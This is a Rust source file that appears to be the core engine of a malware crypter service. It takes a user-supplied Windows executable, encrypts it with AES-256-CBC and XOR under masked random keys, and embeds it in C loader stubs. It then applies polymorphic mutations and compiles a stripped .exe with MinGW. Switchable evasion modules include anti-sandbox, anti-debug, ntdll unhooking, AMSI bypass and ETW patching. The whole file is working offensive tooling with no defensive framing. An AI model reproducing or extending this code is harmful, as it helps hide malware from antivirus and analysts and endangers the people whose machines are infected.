//! Crypter engine — encrypts user-supplied PE files and compiles a loader stub.
//!
//! Pipeline:
//!   1. Validate PE (MZ + PE signature, size limit)
//!   2. Encrypt payload: XOR with random 32-byte key, then AES-256-CBC
//!   3. Generate stub source: patch in encrypted payload, keys, IV, options
//!   4. Compile with MinGW GCC
//!   5. Return compiled .exe bytes

use rand::rngs::OsRng;
use rand::RngCore;
use std::path::Path;
use std::time::Duration;
use tokio::fs;
use tracing::{error, info};

use crate::polymorph;

/// Maximum input PE size: 10 MB.
/// Larger payloads produce huge C hex arrays that exhaust GCC memory.
const MAX_PAYLOAD_SIZE: usize = 10 * 1024 * 1024;

/// Compilation timeout.
const GCC_TIMEOUT_SECS: u64 = 120;

// ── Request types ─────────────────────────────────────────────────────

#[derive(Debug, Clone)]
pub enum CryptMode {
    RunPE,
    Shellcode,
}

#[derive(Debug, Clone)]
pub struct EvasionOptions {
    pub anti_sandbox: bool,
    pub anti_debug: bool,
    pub unhook_ntdll: bool,
    pub amsi_bypass: bool,
    pub etw_patch: bool,
    pub delayed_exec: bool,
}

#[derive(Debug, Clone)]
pub struct CryptRequest {
    pub payload: Vec<u8>,
    pub mode: CryptMode,
    pub evasion: EvasionOptions,
    pub target_process: String,
    pub sleep_seconds: u32,
}

// ── Helpers ───────────────────────────────────────────────────────────

/// Format a byte slice as a C array initializer: `{ 0xAB, 0xCD, ... }`
///
/// Writes directly to a pre-allocated String to avoid creating millions of
/// intermediate String objects (which would use ~56 bytes of heap per byte of
/// input — a 10 MB payload would consume 560 MB just for the intermediates).
fn bytes_to_c_hex_array(bytes: &[u8]) -> String {
    use std::fmt::Write;
    // Each byte → "0xAB" (4 chars) + ", " (2 chars) ≈ 6 chars per byte
    // Plus line formatting ("    " prefix, newlines) ≈ 6 chars per 16 bytes
    let estimated = 3 + bytes.len() * 6 + (bytes.len() / 16 + 1) * 6;
    let mut out = String::with_capacity(estimated);
    out.push_str("{\n");
    let num_chunks = (bytes.len() + 15) / 16;
    for (i, chunk) in bytes.chunks(16).enumerate() {
        out.push_str("    ");
        for (j, b) in chunk.iter().enumerate() {
            if j > 0 { out.push_str(", "); }
            let _ = write!(out, "0x{:02X}", b);
        }
        if i < num_chunks - 1 {
            out.push_str(",\n");
        } else {
            out.push('\n');
        }
    }
    out.push('}');
    out
}

/// Sanitize a string for safe interpolation into a C wide string literal.
fn sanitize_for_c_wstring(s: &str) -> String {
    s.chars()
        .filter(|c| !c.is_control())
        .collect::<String>()
        .replace('\\', "\\\\")
        .replace('"', "\\\"")
}

/// XOR encrypt data in-place with a key.
fn xor_encrypt(data: &mut [u8], key: &[u8; 32]) {
    for (i, byte) in data.iter_mut().enumerate() {
        *byte ^= key[i % 32];
    }
}

/// AES-256-CBC encrypt using the `aes` + `cbc` crates.
fn aes_256_cbc_encrypt(plaintext: &[u8], key: &[u8; 32], iv: &[u8; 16]) -> Vec<u8> {
    use aes::Aes256;
    use cbc::{Encryptor, cipher::{BlockEncryptMut, KeyIvInit, block_padding::Pkcs7}};

    type Aes256CbcEnc = Encryptor<Aes256>;

    let encryptor = Aes256CbcEnc::new(key.into(), iv.into());
    // Allocate buffer with room for PKCS7 padding (up to 16 extra bytes)
    let pad_len = 16 - (plaintext.len() % 16);
    let mut buf = vec![0u8; plaintext.len() + pad_len];
    buf[..plaintext.len()].copy_from_slice(plaintext);
    let ct = encryptor
        .encrypt_padded_mut::<Pkcs7>(&mut buf, plaintext.len())
        .expect("buffer is correctly sized for PKCS7 padding");
    ct.to_vec()
}

// ── Resolve GCC (reuse builder logic) ─────────────────────────────────

fn resolve_gcc_path(configured_path: &str) -> Result<String, String> {
    if Path::new(configured_path).exists() {
        return Ok(configured_path.to_string());
    }
    let which_cmd = if cfg!(windows) { "where" } else { "which" };
    let which_arg = if cfg!(windows) { "gcc" } else { "x86_64-w64-mingw32-gcc" };
    let output = std::process::Command::new(which_cmd)
        .arg(which_arg)
        .output()
        .map_err(|e| format!("Failed to find GCC: {}", e))?;
    if output.status.success() {
        let path = String::from_utf8_lossy(&output.stdout)
            .lines()
            .next()
            .unwrap_or("")
            .trim()
            .to_string();
        if !path.is_empty() && Path::new(&path).exists() {
            return Ok(path);
        }
    }
    Err(format!("GCC not found at '{}' and PATH lookup failed", configured_path))
}

/// Detect GCC internal directory name ("lib" vs "libexec").
fn detect_gcc_internal_dir(gcc_path: &str) -> String {
    let mingw_root = Path::new(gcc_path)
        .parent()
        .and_then(|p| p.parent())
        .unwrap_or(Path::new("."));
    if mingw_root.join("libexec").join("gcc").exists() {
        "libexec".to_string()
    } else {
        "lib".to_string()
    }
}

/// Detect GCC version directory.
fn detect_gcc_version(gcc_path: &str, internal_dir: &str) -> String {
    let mingw_root = Path::new(gcc_path)
        .parent()
        .and_then(|p| p.parent())
        .unwrap_or(Path::new("."));
    let gcc_dir = mingw_root
        .join(internal_dir)
        .join("gcc")
        .join("x86_64-w64-mingw32");
    if let Ok(entries) = std::fs::read_dir(&gcc_dir) {
        for entry in entries.flatten() {
            let name = entry.file_name().to_string_lossy().to_string();
            if name.starts_with(|c: char| c.is_ascii_digit()) {
                return name;
            }
        }
    }
    "15.1.0".to_string()
}

// ── Memory diagnostics ──────────────────────────────────────────────

/// Read current process RSS from /proc/self/statm (Linux only).
fn rss_mb() -> f64 {
    std::fs::read_to_string("/proc/self/statm")
        .ok()
        .and_then(|s| s.split_whitespace().nth(1)?.parse::<u64>().ok())
        .map(|pages| pages as f64 * 4.0 / 1024.0) // pages → MB
        .unwrap_or(0.0)
}

// ── Main build pipeline ───────────────────────────────────────────────

/// Run the crypter pipeline. Returns the compiled .exe bytes.
pub async fn crypt(
    req: &CryptRequest,
    stubs_dir: &Path,
    gcc_configured_path: &str,
    output_dir: &Path,
) -> Result<Vec<u8>, String> {
    info!(rss_mb = rss_mb(), payload_bytes = req.payload.len(), "CRYPT [0] start");

    // ── 1. Validate PE ────────────────────────────────────────────────
    if req.payload.len() > MAX_PAYLOAD_SIZE {
        return Err(format!("Payload too large ({} bytes, max {} bytes)",
                           req.payload.len(), MAX_PAYLOAD_SIZE));
    }
    if req.payload.len() < 64 {
        return Err("Payload too small to be a valid PE".into());
    }
    if req.payload[0] != b'M' || req.payload[1] != b'Z' {
        return Err("Invalid PE: missing MZ signature".into());
    }
    let pe_offset = u32::from_le_bytes([
        req.payload[0x3C], req.payload[0x3D], req.payload[0x3E], req.payload[0x3F],
    ]) as usize;
    if pe_offset + 4 > req.payload.len() {
        return Err("Invalid PE: e_lfanew out of bounds".into());
    }
    if &req.payload[pe_offset..pe_offset + 4] != b"PE\0\0" {
        return Err("Invalid PE: missing PE\\0\\0 signature".into());
    }

    // ── 2. Encrypt payload ────────────────────────────────────────────
    info!(rss_mb = rss_mb(), "CRYPT [1] PE validated");
    let mut xor_key = [0u8; 32];
    let mut aes_key = [0u8; 32];
    let mut aes_iv = [0u8; 16];
    OsRng.fill_bytes(&mut xor_key);
    OsRng.fill_bytes(&mut aes_key);
    OsRng.fill_bytes(&mut aes_iv);

    // AES-256-CBC first, then XOR (decryption reverses: XOR first, then AES)
    let aes_encrypted = aes_256_cbc_encrypt(&req.payload, &aes_key, &aes_iv);
    let mut encrypted = aes_encrypted;
    xor_encrypt(&mut encrypted, &xor_key);

    info!(rss_mb = rss_mb(), encrypted_len = encrypted.len(), "CRYPT [2] encrypted");
    // ── 3. Generate stub source ───────────────────────────────────────
    let build_id = uuid::Uuid::new_v4().to_string();
    let work_dir_rel = output_dir.join(format!("crypt_{}", build_id));
    fs::create_dir_all(&work_dir_rel)
        .await
        .map_err(|e| format!("Failed to create work dir: {}", e))?;
    // Canonicalize so all paths in GCC response file are absolute
    let work_dir = std::fs::canonicalize(&work_dir_rel)
        .unwrap_or(work_dir_rel.to_path_buf());

    // Copy all stub files to work dir
    let stub_files = [
        "stub_main.c", "decrypt_layer.c", "decrypt_layer.h", "evasion.h",
        "api_resolve.c", "api_resolve.h",
        "reflective_stub.c", "shellcode_stub.c",
        "evasion_anti_sandbox.c", "evasion_anti_debug.c",
        "evasion_unhook.c", "evasion_amsi.c", "evasion_etw.c", "evasion_sleep.c",
    ];
    for file in &stub_files {
        let src = stubs_dir.join(file);
        let dst = work_dir.join(file);
        if src.exists() {
            fs::copy(&src, &dst)
                .await
                .map_err(|e| format!("Failed to copy {}: {}", file, e))?;
        }
    }

    // Patch decrypt_layer.c with actual payload and keys
    let decrypt_path = work_dir.join("decrypt_layer.c");
    let decrypt_src = fs::read_to_string(&decrypt_path)
        .await
        .map_err(|e| format!("Failed to read decrypt_layer.c: {}", e))?
        .replace("\r\n", "\n"); // Normalize Windows line endings from stubs

    // Generate per-build key mask and XOR all keys with it
    let mut key_mask = [0u8; 32];
    OsRng.fill_bytes(&mut key_mask);

    let xor_key_enc: Vec<u8> = xor_key.iter().enumerate()
        .map(|(i, b)| b ^ key_mask[i % 32]).collect();
    let aes_key_enc: Vec<u8> = aes_key.iter().enumerate()
        .map(|(i, b)| b ^ key_mask[i % 32]).collect();
    let aes_iv_enc: Vec<u8> = aes_iv.iter().enumerate()
        .map(|(i, b)| b ^ key_mask[i % 32]).collect();

    // Patch placeholders.  We do the small ones (keys, IV, len) with .replace()
    // on the small template (~1 KB) FIRST, then insert the large payload hex
    // array LAST to avoid copying the multi-MB result through further replaces.
    let small_patched = decrypt_src
        .replace(
            "/* CRYPTER_KEY_MASK_PLACEHOLDER */\nstatic const uint8_t KEY_MASK[32] = { 0 };",
            &format!("static const uint8_t KEY_MASK[32] = {};", bytes_to_c_hex_array(&key_mask)),
        )
        .replace(
            "/* CRYPTER_XOR_KEY_ENC_PLACEHOLDER */\nstatic const uint8_t XOR_KEY_ENC[32] = { 0 };",
            &format!("static const uint8_t XOR_KEY_ENC[32] = {};", bytes_to_c_hex_array(&xor_key_enc)),
        )
        .replace(
            "/* CRYPTER_AES_KEY_ENC_PLACEHOLDER */\nstatic const uint8_t AES_KEY_ENC[32] = { 0 };",
            &format!("static const uint8_t AES_KEY_ENC[32] = {};", bytes_to_c_hex_array(&aes_key_enc)),
        )
        .replace(
            "/* CRYPTER_AES_IV_ENC_PLACEHOLDER */\nstatic const uint8_t AES_IV_ENC[16] = { 0 };",
            &format!("static const uint8_t AES_IV_ENC[16] = {};", bytes_to_c_hex_array(&aes_iv_enc)),
        )
        .replace(
            "/* CRYPTER_PAYLOAD_LEN_PLACEHOLDER */\nstatic const uint32_t PAYLOAD_LEN = 0;",
            &format!("static const uint32_t PAYLOAD_LEN = {};", encrypted.len()),
        );

    // Insert the payload hex array last — build the result by splitting at the
    // placeholder to avoid a full-copy .replace() on the huge string.
    let payload_placeholder = "/* CRYPTER_PAYLOAD_PLACEHOLDER */\nstatic const uint8_t ENCRYPTED_PAYLOAD[] = { 0 };";
    info!(rss_mb = rss_mb(), "CRYPT [3a] small patches done");
    let payload_hex = bytes_to_c_hex_array(&encrypted);
    info!(rss_mb = rss_mb(), hex_len = payload_hex.len(), "CRYPT [3b] payload hex generated");
    let patched = if let Some(pos) = small_patched.find(payload_placeholder) {
        let mut result = String::with_capacity(
            small_patched.len() - payload_placeholder.len() + payload_hex.len() + 50,
        );
        result.push_str(&small_patched[..pos]);
        result.push_str("static const uint8_t ENCRYPTED_PAYLOAD[] = ");
        result.push_str(&payload_hex);
        result.push(';');
        result.push_str(&small_patched[pos + payload_placeholder.len()..]);
        result
    } else {
        // Fallback: placeholder not found (shouldn't happen)
        small_patched.replace(payload_placeholder,
            &format!("static const uint8_t ENCRYPTED_PAYLOAD[] = {};", payload_hex))
    };
    // Free the hex array now that it's been embedded
    drop(payload_hex);
    info!(rss_mb = rss_mb(), patched_len = patched.len(), "CRYPT [3c] patched file built");

    fs::write(&decrypt_path, &patched)
        .await
        .map_err(|e| format!("Failed to write patched decrypt_layer.c: {}", e))?;

    // Patch evasion_sleep.c with sleep duration
    if req.evasion.delayed_exec && req.sleep_seconds > 0 {
        let sleep_path = work_dir.join("evasion_sleep.c");
        if let Ok(sleep_src) = fs::read_to_string(&sleep_path).await.map(|s| s.replace("\r\n", "\n")) {
            let patched_sleep = sleep_src.replace(
                "/* CRYPTER_SLEEP_SECONDS_PLACEHOLDER */\nstatic const uint32_t SLEEP_SECONDS = 0;",
                &format!("static const uint32_t SLEEP_SECONDS = {};", req.sleep_seconds),
            );
            let _ = fs::write(&sleep_path, &patched_sleep).await;
        }
    }

    // Reflective stub doesn't need target process patching (in-process loading)

    // ── 3b. Apply polymorphic + metamorphic mutations ──────────────
    info!(rss_mb = rss_mb(), "CRYPT [4] pre-polymorph");
    let poly_extra_flags =
        polymorph::mutate_sources(&work_dir, &polymorph::MutationConfig::default())?;
    info!(rss_mb = rss_mb(), "CRYPT [5] post-polymorph");

    // ── 4. Compile ────────────────────────────────────────────────────
    let gcc_path = resolve_gcc_path(gcc_configured_path)?;
    let gcc_internal_dir = detect_gcc_internal_dir(&gcc_path);
    let gcc_version = detect_gcc_version(&gcc_path, &gcc_internal_dir);

    let mingw_bin = Path::new(&gcc_path)
        .parent()
        .ok_or("Cannot determine MinGW bin dir")?;
    let mingw_root = mingw_bin
        .parent()
        .ok_or("Cannot determine MinGW root dir")?;

    // Build source file list
    let mut sources: Vec<String> = vec![
        "stub_main.c".to_string(),
        "decrypt_layer.c".to_string(),
        "api_resolve.c".to_string(),
    ];

    // Add mode stub
    match req.mode {
        CryptMode::RunPE => sources.push("reflective_stub.c".to_string()),
        CryptMode::Shellcode => sources.push("shellcode_stub.c".to_string()),
    }

    // Add enabled evasion modules
    if req.evasion.anti_sandbox { sources.push("evasion_anti_sandbox.c".to_string()); }
    if req.evasion.anti_debug { sources.push("evasion_anti_debug.c".to_string()); }
    if req.evasion.unhook_ntdll { sources.push("evasion_unhook.c".to_string()); }
    if req.evasion.amsi_bypass { sources.push("evasion_amsi.c".to_string()); }
    if req.evasion.etw_patch { sources.push("evasion_etw.c".to_string()); }
    if req.evasion.delayed_exec { sources.push("evasion_sleep.c".to_string()); }

    let source_paths: Vec<String> = sources
        .iter()
        .map(|s| work_dir.join(s).to_string_lossy().replace('\\', "/"))
        .collect();

    let output_exe = work_dir.join("crypted.exe");

    // Build defines
    let mut defines: Vec<String> = vec![];
    match req.mode {
        CryptMode::RunPE => defines.push("-DCRYPT_MODE_RUNPE".to_string()),
        CryptMode::Shellcode => defines.push("-DCRYPT_MODE_SHELLCODE".to_string()),
    }
    if req.evasion.anti_sandbox { defines.push("-DEVASION_ANTI_SANDBOX".to_string()); }
    if req.evasion.anti_debug { defines.push("-DEVASION_ANTI_DEBUG".to_string()); }
    if req.evasion.unhook_ntdll { defines.push("-DEVASION_UNHOOK_NTDLL".to_string()); }
    if req.evasion.amsi_bypass { defines.push("-DEVASION_AMSI_BYPASS".to_string()); }
    if req.evasion.etw_patch { defines.push("-DEVASION_ETW_PATCH".to_string()); }
    if req.evasion.delayed_exec { defines.push("-DEVASION_DELAYED_EXEC".to_string()); }

    // GCC tool resolution flags
    let tool_prefix = format!("-B{}/{}/gcc/x86_64-w64-mingw32/{}/",
        mingw_root.display().to_string().replace('\\', "/"), gcc_internal_dir, gcc_version);
    let binutils_prefix = format!("-B{}/x86_64-w64-mingw32/bin/",
        mingw_root.display().to_string().replace('\\', "/"));

    // Include path for stub headers
    let include_flag = format!("-I{}", work_dir.to_string_lossy().replace('\\', "/"));

    // Determine optimization level: use Layer 7 override if present, else default -O2
    let opt_level = poly_extra_flags
        .iter()
        .find(|f| f.starts_with("-O"))
        .cloned()
        .unwrap_or_else(|| "-O2".to_string());

    let mut args: Vec<String> = vec![
        tool_prefix,
        binutils_prefix,
        opt_level,
        "-s".to_string(),
        "-mwindows".to_string(),
        "-fno-stack-protector".to_string(),
        "-fno-asynchronous-unwind-tables".to_string(),
        include_flag,
    ];

    // Add remaining polymorphic flags (everything except -O which was already applied)
    args.extend(
        poly_extra_flags
            .iter()
            .filter(|f| !f.starts_with("-O"))
            .cloned(),
    );

    args.extend(defines);
    args.extend(source_paths);
    args.extend([
        "-lbcrypt".to_string(),
        "-lkernel32".to_string(),
        "-o".to_string(),
        output_exe.to_string_lossy().replace('\\', "/"),
    ]);

    // Write response file
    let rsp_path = work_dir.join("build.rsp");
    let rsp_content = args.iter()
        .map(|a| if a.contains(' ') { format!("\"{}\"", a) } else { a.clone() })
        .collect::<Vec<_>>()
        .join("\n");
    fs::write(&rsp_path, &rsp_content)
        .await
        .map_err(|e| format!("Failed to write build.rsp: {}", e))?;

    // Build PATH for MinGW tools
    let system_path = std::env::var("PATH").unwrap_or_default();
    let path_sep = if cfg!(windows) { ";" } else { ":" };
    let mingw_path = format!(
        "{}{}{}{}{}{}{}",
        mingw_bin.display(), path_sep,
        mingw_root.join(&gcc_internal_dir).join("gcc").join("x86_64-w64-mingw32").join(&gcc_version).display(), path_sep,
        mingw_root.join("x86_64-w64-mingw32").join("bin").display(), path_sep,
        system_path
    );

    info!(rss_mb = rss_mb(), "CRYPT [6] pre-GCC");
    // Use absolute path for the response file so it works regardless of CWD
    let rsp_abs = std::fs::canonicalize(&rsp_path)
        .unwrap_or_else(|_| rsp_path.clone())
        .to_string_lossy()
        .replace('\\', "/");
    let mut cmd = tokio::process::Command::new(&gcc_path);
    cmd.arg(&format!("@{}", rsp_abs));
    cmd.current_dir(mingw_bin);
    cmd.env("PATH", &mingw_path);

    let output = tokio::time::timeout(
        Duration::from_secs(GCC_TIMEOUT_SECS),
        cmd.output(),
    )
    .await
    .map_err(|_| format!("Crypter compilation timed out after {}s", GCC_TIMEOUT_SECS))?
    .map_err(|e| format!("Failed to execute GCC: {}", e))?;

    if !output.status.success() {
        let stderr = String::from_utf8_lossy(&output.stderr);
        error!(build_id = %build_id, stderr = %stderr, "Crypter compilation failed");
        // Clean up
        let _ = fs::remove_dir_all(&work_dir).await;
        return Err(format!("Compilation failed: {}", stderr));
    }

    info!(rss_mb = rss_mb(), "CRYPT [7] post-GCC");
    // ── 5. Read output and clean up ───────────────────────────────────
    let exe_bytes = fs::read(&output_exe)
        .await
        .map_err(|e| format!("Failed to read compiled exe: {}", e))?;

    info!(build_id = %build_id, size = exe_bytes.len(), "Crypter build completed");

    // Clean up work directory
    let _ = fs::remove_dir_all(&work_dir).await;

    Ok(exe_bytes)
}
